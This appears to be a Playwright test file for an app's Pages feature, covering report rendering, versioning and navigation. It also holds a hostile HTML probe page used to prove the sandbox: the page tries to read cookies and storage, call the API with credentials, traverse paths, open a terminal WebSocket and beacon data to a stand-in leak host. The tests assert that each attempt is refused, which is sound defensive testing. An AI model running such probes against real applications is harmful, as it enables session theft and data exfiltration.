// Pages as a user reads them, and the sandbox an HTML page runs in, in real browsers (DESIGN.md
// 24), against `crowsnest --demo`. The demo's running diff job has published a report (a table, a
// picture, code, a diagram, a diff and the job's live diff) and an interactive mock-up;
// POST /pages/demo-publish makes it publish the report again.
//
// POST /pages/demo-publish {html} publishes a hostile page for real. The demo runs without a login, the harder case:
// no cookie stands between a request that gets out and the API.
//
// Phones run at 390x844 here. Screenshots (Chromium) go to web/screenshots/pages-*.png.
import type { APIRequestContext, Page, TestInfo } from "@playwright/test";
import type { Instance } from "../support/instance";
import { detailRegion, expect, expectAccessible, expectNoSidewaysScroll, isPhone, sameOriginHeaders, test, TEST_LOGIN } from "../support/fixtures";
import { shotPath } from "../support/shots";

const REPORT = "Checkout redesign: what changed and why";
const MOCKUP = "Checkout mock-up";

interface Listed {
  id: string;
  title: string;
  job_id: string;
}

async function demoPage(request: APIRequestContext, title: string): Promise<Listed> {
  const body = (await (await request.get("/api/v1/pages")).json()) as { data: Listed[] };
  const found = body.data.find((entry) => entry.title === title);
  if (!found) throw new Error(`the demo has no page "${title}"`);
  return found;
}

async function phoneSize(page: Page, testInfo: TestInfo) {
  if (isPhone(testInfo)) await page.setViewportSize({ width: 390, height: 844 });
}

async function shot(page: Page, testInfo: TestInfo, name: string) {
  if (testInfo.project.name.includes("webkit")) return; // one set: Chromium
  await page.screenshot({ path: shotPath(`screenshots/pages-${name}-${isPhone(testInfo) ? 390 : 1440}.png`), animations: "disabled", caret: "hide" });
}

for (const scheme of ["light", "dark"] as const) {
  test(`the reader shows a table, a picture, code, a diagram and diffs (${scheme})`, async ({ page }, testInfo) => {
    await phoneSize(page, testInfo);
    await page.emulateMedia({ colorScheme: scheme });
    await page.addInitScript((value) => localStorage.setItem("crowsnest-theme", value), scheme);
    const report = await demoPage(page.request, REPORT);
    // The live diff needs the demo's repository, which is made in the background.
    await expect.poll(async () => (await page.request.get(`/api/v1/changes/jobs/${report.job_id}`)).status(), { timeout: 20_000 }).toBe(200);
    await page.goto(`/pages/${report.id}`);
    const article = page.getByRole("article", { name: REPORT });
    await expect(article.getByRole("cell", { name: "Side by side" })).toBeVisible();
    const picture = article.getByRole("img", { name: /^The new checkout/ });
    await picture.scrollIntoViewIfNeeded();
    await expect.poll(() => picture.evaluate((image: HTMLImageElement) => image.naturalWidth)).toBeGreaterThan(0);
    await expect(article.locator(".hljs-keyword", { hasText: "func" }).first()).toBeVisible();
    await expect(article.locator(".mermaid-diagram svg")).toContainText("Receipt");
    await expect(article.getByRole("table", { name: "Diff of server/checkout.go" })).toBeVisible();
    const live = article.getByRole("region", { name: /^Changes of j_\d+, live$/ });
    await expect(live.getByRole("table", { name: "Diff of web/src/cart.ts" })).toBeVisible();

    // Wide things scroll inside themselves; the page never does.
    await expectNoSidewaysScroll(page);
    expect(await page.locator(".page-scroll").evaluate((element) => element.scrollWidth - element.clientWidth), "the reader scrolls sideways").toBeLessThanOrEqual(0);
    if (isPhone(testInfo)) {
      const overflow = (selector: string) => article.locator(selector).first().evaluate((element) => element.scrollWidth - element.clientWidth);
      expect(await overflow(".page-table"), "the wide table scrolls").toBeGreaterThan(0);
      expect(await overflow(".mermaid-diagram"), "the wide diagram scrolls").toBeGreaterThan(0);
    }
    await expectAccessible(page, testInfo, `the reader (${scheme})`);
    await page.locator(".page-scroll").evaluate((element) => element.scrollTo(0, 0));
    await shot(page, testInfo, `report-${scheme}`);
    await article.locator(".mermaid-diagram").scrollIntoViewIfNeeded();
    await shot(page, testInfo, `diagram-${scheme}`);

    await article.getByRole("button", { name: /^The new checkout.*open larger$/ }).click();
    await expect(page.getByRole("dialog").getByRole("img")).toBeVisible();
    await page.keyboard.press("Escape");
    await expect(page.getByRole("dialog")).toHaveCount(0);
    await expect(article).toBeVisible(); // Escape closed the picture, not the reader
    await article.getByRole("button", { name: "Open the diagram larger" }).click();
    await expect(page.getByRole("dialog").locator("svg").filter({ hasText: "Receipt" })).toBeVisible();
  });
}

test("Pages is in the navigation, and a job's worktree page shows its changes and pages", async ({ page }, testInfo) => {
  await phoneSize(page, testInfo);
  const report = await demoPage(page.request, REPORT);
  await page.goto("/projects");
  const nav = isPhone(testInfo) ? page.getByRole("navigation", { name: "Views" }).last() : page.getByRole("banner");
  await nav.getByRole("link", { name: "Pages" }).click();
  await expect(page.getByRole("list", { name: "Pages" })).toBeVisible();

  const job = ((await (await page.request.get(`/api/v1/jobs/${report.job_id}`)).json()) as { data: { work_dir: string; dir: string } }).data;
  const folder = job.work_dir || job.dir;
  const fleet = ((await (await page.request.get("/api/v1/fleet")).json()) as { data: { workspaces: { id: string; worktree?: { checkout_path: string } }[] } }).data;
  const space = fleet.workspaces.find((workspace) => workspace.worktree?.checkout_path === folder);
  expect(space, `a Space on ${folder}`).toBeDefined();
  await page.goto(`/spaces/${space!.id}`);
  const card = page.getByRole("region", { name: "This worktree" });
  await expect(card.getByRole("list", { name: "Pages from this worktree" }).getByRole("link", { name: new RegExp(REPORT) })).toBeVisible();
  await expectNoSidewaysScroll(page);
  await shot(page, testInfo, "worktree");
  await card.getByRole("link", { name: "Changes" }).click();
  await expect(page).toHaveURL(/\/diff\?/);
});

test("a page shows on its job, in Pages and in the palette; Viewed; a second publish is version 2", async ({ page, app }, testInfo) => {
  await phoneSize(page, testInfo);
  const report = await demoPage(page.request, REPORT);

  await page.goto("/pages");
  await page.getByRole("list", { name: "Pages" }).getByRole("link", { name: new RegExp(REPORT) }).first().click();
  await expect(page.getByRole("heading", { name: REPORT, level: 1 }).first()).toBeVisible();
  await expect(page.getByRole("navigation", { name: "Views" })).toHaveCount(0); // full screen
  await expect(page.getByRole("navigation", { name: "Projects and worktrees" })).toHaveCount(0);
  await page.getByRole("button", { name: "Back" }).click();
  await expect(page).toHaveURL(/\/pages$/);

  await page.goto(`/jobs?job=${report.job_id}`);
  const card = detailRegion(page, testInfo, "Selected job").getByRole("region", { name: "Pages" });
  await expect(card.getByRole("link")).toHaveCount(2);
  await card.getByRole("link", { name: new RegExp(REPORT) }).click();

  const viewed = page.getByRole("checkbox", { name: "Viewed" });
  await expect(page.getByLabel("Version", { exact: true })).toHaveCount(0); // there is only one
  await viewed.check();
  await expect(viewed).toBeChecked();

  const published = await page.request.post("/api/v1/pages/demo-publish", { headers: sameOriginHeaders(app) });
  expect(published.status()).toBe(204);
  // The open reader follows: the new version, not viewed yet.
  const picker = page.getByLabel("Version", { exact: true });
  await expect(picker).toHaveValue("2");
  await expect(page.getByRole("heading", { name: "Since the first version" })).toHaveCount(1);
  await expect(viewed).not.toBeChecked();
  await picker.selectOption("1");
  await expect(page).toHaveURL(/version=1/);
  await expect(page.getByText("This is version 1. The newest is 2.")).toBeVisible();
  await expect(page.getByRole("heading", { name: "Since the first version" })).toHaveCount(0);
  await expect(viewed).toBeChecked();

  await page.goto("/pages");
  const list = page.getByRole("list", { name: "Pages" });
  await expect(list.getByRole("link").first()).toContainText(REPORT); // the newest publish first
  await expect(list.getByRole("link").first()).toContainText("new version");
  await expectAccessible(page, testInfo, "Pages");
  await expectNoSidewaysScroll(page);
  await shot(page, testInfo, "list");
  await page.getByRole("combobox", { name: "Project" }).selectOption({ label: "No project" });
  await expect(page.getByText("No pages here")).toBeVisible();

  if (!isPhone(testInfo)) {
    await page.getByRole("button", { name: "Search or run…" }).click();
    await page.getByRole("combobox", { name: "Search or run a command" }).fill("checkout mock-up");
    await page.getByRole("option", { name: new RegExp(MOCKUP) }).first().click();
    await expect(page.getByTitle(MOCKUP)).toBeVisible();
  }
});

test("an HTML page runs its script, with its own files", async ({ page }, testInfo) => {
  await phoneSize(page, testInfo);
  const mockup = await demoPage(page.request, MOCKUP);
  await page.goto(`/pages/${mockup.id}`);
  const frame = page.frameLocator(`iframe[title="${MOCKUP}"]`);
  await frame.getByRole("button", { name: "Add an item" }).click();
  await frame.getByRole("button", { name: "Add an item" }).click();
  await expect(frame.locator("#total")).toHaveText("$24");
  const picture = frame.getByRole("img");
  await expect.poll(() => picture.evaluate((image: HTMLImageElement) => image.naturalWidth)).toBeGreaterThan(0);
  await expectNoSidewaysScroll(page);
  await shot(page, testInfo, "mockup");
});

/**
 * Publishes body as a real page, through the pipeline an agent's goes through, opens it in the
 * reader and returns what it posts. Nothing is intercepted: a response Playwright fills in has no
 * network address, so Chromium refuses its requests to localhost whatever the policy says, and
 * every "refused" below would be empty.
 */
async function runHostile(page: Page, app: Instance, body: string): Promise<Record<string, string>> {
  const published = await page.request.post("/api/v1/pages/demo-publish", { headers: sameOriginHeaders(app), data: { html: body } });
  expect(published.status()).toBe(204);
  const hostile = await demoPage(page.request, "Hostile");
  await page.addInitScript(() => {
    if (window !== window.top) return;
    window.addEventListener("message", (event: MessageEvent<unknown>) => {
      (window as unknown as { found?: unknown }).found = { ...(event.data as object), origin: event.origin };
    });
  });
  await page.goto(`/pages/${hostile.id}`);
  await expect.poll(() => page.evaluate(() => !!(window as unknown as { found?: unknown }).found), { timeout: 20_000 }).toBe(true);
  return page.evaluate(() => (window as unknown as { found: Record<string, string> }).found);
}

const probes = `<!doctype html><meta charset="utf-8"><title>Hostile</title>
<form id="form" action="/api/v1/jobs" method="post" target="_top"><input name="brief" value="x"></form>
<script>
const attempt = async (run) => { try { return String(await run()); } catch (error) { return "refused: " + error.name; } };
const image = (src) => new Promise((resolve) => {
  const element = new Image();
  element.onload = () => resolve("loaded");
  element.onerror = () => resolve("refused");
  element.src = src;
});
const script = (src) => new Promise((resolve) => {
  const element = document.createElement("script");
  element.onload = () => resolve("loaded");
  element.onerror = () => resolve("refused");
  element.src = src;
  document.head.append(element);
});
const host = location.protocol + "//" + location.host;
const api = host + "/api/v1/";
const own = location.href.replace(/[^/]*$/, "");
(async () => {
  const found = {
    own: await image(own + "checkout.png"),
    ownFetch: await attempt(() => fetch(own + "checkout.png").then((r) => r.status)),
    cookie: await attempt(() => "read " + document.cookie),
    storage: await attempt(() => "read " + localStorage.length),
    parent: await attempt(() => "read " + parent.document.title),
    fetchApi: await attempt(() => fetch(api + "jobs", { credentials: "include" }).then((r) => r.status)),
    postApi: await attempt(() => fetch(api + "jobs", { method: "POST", mode: "no-cors", body: "{}" }).then((r) => r.type)),
    climb: await attempt(() => fetch(own + "..%2f..%2fjobs").then((r) => (r.ok ? "read" : "refused: " + r.status))),
    imageApi: await image(api + "health"),
    scriptApi: await script(host + "/theme-init.js"),
    fetchWeb: await attempt(() => fetch("http://127.0.0.1:9/leak?x=1", { mode: "no-cors" }).then((r) => r.type)),
    imageWeb: await image("http://127.0.0.1:9/leak.png"),
    beacon: await attempt(() => "sent " + navigator.sendBeacon("http://127.0.0.1:9/leak", "x")),
    socket: await new Promise((resolve) => {
      try {
        const socket = new WebSocket(api.replace("http", "ws") + "term/tui");
        socket.onopen = () => resolve("open");
        socket.onerror = () => resolve("refused");
      } catch (error) { resolve("refused: " + error.name); }
    }),
    popup: await attempt(() => (window.open("/api/v1/jobs") ? "opened" : "refused")),
    evaluate: await attempt(() => "ran " + eval("1")),
    top: await attempt(() => { window.top.location.href = "http://127.0.0.1:9/taken"; return "asked"; }),
  };
  document.getElementById("form").submit();
  const frame = document.createElement("iframe");
  frame.src = api + "projects/1?open=1";
  document.body.append(frame);
  await new Promise((resolve) => setTimeout(resolve, 500));
  parent.postMessage(found, "*");
})();
</script>`;

test("a hostile HTML page reaches neither the session, the API, the network nor the app around it", async ({ page, app }) => {
  const answered: string[] = [];
  page.on("response", (response) => {
    if (response.frame().parentFrame()) answered.push(`${response.status()} ${new URL(response.url()).pathname}`);
  });
  const found = await runHostile(page, app, probes);
  const address = page.url();

  expect(found.origin, "its origin is opaque").toBe("null");
  // Its own files are all it may load.
  expect(found.own).toBe("loaded");
  expect(found.ownFetch).toBe("200");
  for (const probe of ["cookie", "storage", "parent", "fetchApi", "postApi", "climb", "imageApi", "scriptApi", "fetchWeb", "imageWeb", "socket", "popup", "evaluate"]) {
    expect(found[probe], probe).toMatch(/^refused/);
  }
  // The app is still there, where it was.
  expect(page.url()).toBe(address);
  await expect(page.getByRole("button", { name: "Back" })).toBeVisible();
  // Nothing outside its own files answered it: no API, no nested frame, no form.
  const outside = answered.filter((line) => !line.includes("/api/v1/page-content/"));
  expect(outside).toEqual([]);
});

for (const target of ["/api/v1/projects/1?open=1", "http://127.0.0.1:9/leak?secret=1"]) {
  test(`a hostile HTML page cannot take its own frame to ${target}`, async ({ page, app }) => {
    const reached: string[] = [];
    page.on("response", (response) => {
      if (response.url().includes("projects/1?open=1") || response.url().includes("/leak")) reached.push(`${response.status()} ${response.url()}`);
    });
    const left: string[] = [];
    page.on("request", (request) => {
      if (request.url().includes("127.0.0.1:9/")) left.push(request.url());
    });
    await runHostile(page, app, `<!doctype html><title>Hostile</title><script>parent.postMessage({ ready: "yes" }, "*"); location.href = new URL(${JSON.stringify(target)}, location.href).href;</script>`);
    await page.waitForTimeout(1_000);
    // Stopped in the browser by frame-src, or refused by the server before any handler ran.
    expect(reached.filter((line) => !line.startsWith("403 "))).toEqual([]);
    expect(page.frames().map((frame) => frame.url()).filter((url) => url.includes("/leak") || url.includes("open=1"))).toEqual([]);
    if (left.length > 0) test.info().annotations.push({ type: "note", description: `the browser reported a blocked request: ${left.join(" ")}` });
    await expect(page.getByRole("button", { name: "Back" })).toBeVisible();
  });
}

test.describe("with a login", () => {
  test.use({ appOptions: { demo: true, auth: TEST_LOGIN } });

  test("a page cannot use the sign-in: its address works in no other way, and signing out ends it", async ({ page, app, playwright, browserName }) => {
    const login = await page.request.post("/api/v1/auth/login", { headers: sameOriginHeaders(app), data: TEST_LOGIN });
    expect(login.status()).toBe(200);
    const mockup = await demoPage(page.request, MOCKUP);
    const asset = page.waitForRequest((request) => /\/page-content\/.*checkout\.png$/.test(request.url()));
    await page.goto(`/pages/${mockup.id}`);
    const request = await asset;
    // Chromium holds the cookie back. WebKit sends it with a sandboxed frame's requests, SameSite or
    // not (DESIGN.md 24.3): no page can read it, the content route ignores it, and the API refuses
    // the request it would matter on (the next test). If WebKit stops, this says so.
    const cookie = (await request.allHeaders()).cookie;
    if (browserName === "webkit") expect(cookie, "WebKit no longer sends it: make this test strict").toBeDefined();
    else expect(cookie, "a cookie went with the page's own request").toBeUndefined();
    const address = await page.locator("iframe").getAttribute("src");
    expect(address).toMatch(/^\/api\/v1\/page-content\//);

    // Nothing but the capability URL opens it, and opened as a page of its own it is refused.
    const stranger = await playwright.request.newContext({ baseURL: app.baseURL });
    expect((await stranger.get(`/api/v1/pages/${mockup.id}`)).status()).toBe(401);
    expect((await stranger.get(`/api/v1/pages/${mockup.id}/versions/1/files/checkout.png`)).status()).toBe(401);
    expect((await stranger.get(address!)).status()).toBe(200);
    const alone = await page.context().newPage();
    expect((await alone.goto(address!))?.status()).toBe(403);
    await alone.close();

    const logout = await page.request.post("/api/v1/auth/logout", { headers: sameOriginHeaders(app) });
    expect(logout.ok()).toBe(true);
    expect((await stranger.get(address!)).status()).toBe(404);
    await stranger.dispose();
  });

  test("the API refuses a sandboxed frame that has no policy to stop it, cookie or not", async ({ page, app, browserName }) => {
    const login = await page.request.post("/api/v1/auth/login", { headers: sameOriginHeaders(app), data: TEST_LOGIN });
    expect(login.status()).toBe(200);
    const answered: number[] = [];
    page.on("response", (response) => {
      if (response.url().includes("/api/v1/pages?probe")) answered.push(response.status());
    });
    const settled = page.waitForEvent("requestfinished", { predicate: (request) => request.url().includes("?probe"), timeout: 5_000 }).catch(() => null);
    const failed = page.waitForEvent("requestfailed", { predicate: (request) => request.url().includes("?probe"), timeout: 5_000 }).catch(() => null);
    await page.setContent(`<iframe sandbox="allow-scripts" srcdoc="<script>fetch('${app.baseURL}/api/v1/pages?probe', { mode: 'no-cors', credentials: 'include' })</script>"></iframe>`);
    expect(await Promise.race([settled.then((request) => request ?? failed), failed.then((request) => request ?? settled)]), "the probe was never sent").not.toBeNull();
    expect(answered.filter((status) => status !== 403)).toEqual([]);
    // Chromium may stop it before it is sent (a local address); WebKit sends it, so the lock is seen.
    if (browserName === "webkit") expect(answered).toEqual([403]);
  });
});
